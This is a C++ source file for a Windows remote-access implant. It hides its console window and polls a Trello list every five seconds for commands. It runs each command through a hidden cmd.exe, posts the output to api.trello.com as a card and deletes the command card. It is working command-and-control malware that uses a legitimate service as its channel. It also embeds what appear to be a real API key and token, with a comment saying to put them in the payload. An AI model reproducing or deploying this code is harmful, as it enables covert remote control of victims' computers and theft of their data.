// target.cpp
// Compile: cl /EHsc target.cpp /link winhttp.lib
#include "http_utils.h"
#include <cstdio>
#include <thread>
#include <chrono>

// --- Configuration (embed these in your payload) ---
const std::string API_KEY  = "a2375382ce03d69998c5f008cea2d7fa";
const std::string TOKEN    = "ATTA2fca34e54d2c1c8c415d35b806fd182c0ac1f2b5f92e555c4f0c53b3df5c75e4B1BBAEDA";
const std::string BOARD_ID = "sIW51uJ8";
const std::string COMMANDS_LIST_ID = "6a6ca4a36f0fdda9c3e26595";
const std::string RESULTS_LIST_ID  = "6a6cb0d238443b157e6481cc";

std::wstring BuildPath(const std::string& endpoint) {
    std::string full = endpoint + "?key=" + API_KEY + "&token=" + TOKEN;
    return std::wstring(full.begin(), full.end());
}

// Execute a command and capture its output.
std::string ExecCommand(const std::string& cmd) {
    std::string output;
    HANDLE hRead, hWrite;
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) return "CreatePipe failed";

    STARTUPINFO si = { sizeof(si) };
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = hWrite;
    si.hStdError  = hWrite;

    PROCESS_INFORMATION pi = {0};
    // cmd.exe /c <cmd>
    std::string cmdLine = "cmd.exe /c " + cmd;
    std::vector<char> cmdLineBuf(cmdLine.begin(), cmdLine.end());
    cmdLineBuf.push_back('\0');

    if (CreateProcess(NULL, cmdLineBuf.data(), NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi)) {
        CloseHandle(hWrite);
        char buf[4096];
        DWORD read;
        while (ReadFile(hRead, buf, sizeof(buf), &read, NULL) && read > 0)
            output.append(buf, read);
        CloseHandle(hRead);
        WaitForSingleObject(pi.hProcess, INFINITE);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        CloseHandle(hWrite);
        CloseHandle(hRead);
        return "Failed to execute command";
    }
    return output;
}

int main() {
    // Hide console window (optional)
    ShowWindow(GetConsoleWindow(), SW_HIDE);

    while (true) {
        // 1. Fetch open cards from Commands list
        std::string listPath = "/1/lists/" + COMMANDS_LIST_ID + "/cards?filter=open";
        std::wstring wListPath = BuildPath(listPath);
        std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
        if (cardsJson.empty()) {
            std::this_thread::sleep_for(std::chrono::seconds(5));
            continue;
        }

        // Extract card IDs and names (commands)
        std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
        std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");

        if (!cardIds.empty()) {
            // Process the first card only (oldest? depends on Trello order; we can sort by position later)
            std::string cmdId   = cardIds[0];
            std::string command = cardNames[0];

            // 2. Execute the command
            std::string result = ExecCommand(command);

            // 3. Post result to Results list
            std::string createPath = "/1/cards";
            std::string query = "?key=" + API_KEY + "&token=" + TOKEN +
                                "&idList=" + RESULTS_LIST_ID +
                                "&name=" + "result" +   // short name
                                "&desc=" + result;
            // URL-encode the result (simple version: replace spaces, but for prototype we'll just do basic)
            // In production, use a proper URL encode function.
            std::wstring wCreatePath = BuildPath(createPath + query); // but we already have key/token, so adjust
            // Actually the query parameters are fine; we'll use HttpPost with a JSON body? 
            // Trello POST /1/cards can use query parameters for name, desc, idList.
            // Let's use query parameters: POST /1/cards?key=...&token=...&idList=...&name=...&desc=...
            // We'll build the full URL with all params. HttpPost will send an empty body.
            std::string fullQuery = "?key=" + API_KEY + "&token=" + TOKEN +
                                    "&idList=" + RESULTS_LIST_ID +
                                    "&name=" + command.substr(0, 20) + // name limited
                                    "&desc=" + result;
            std::wstring wCreatePath2 = std::wstring(L"/1/cards") + std::wstring(fullQuery.begin(), fullQuery.end());
            HttpPost(L"api.trello.com", wCreatePath2.c_str(), "");

            // 4. Delete the command card
            std::string deletePath = "/1/cards/" + cmdId;
            std::wstring wDeletePath = BuildPath(deletePath);
            HttpDelete(L"api.trello.com", wDeletePath.c_str());
        }

        // Wait before next poll
        std::this_thread::sleep_for(std::chrono::seconds(5));
    }
    return 0;
}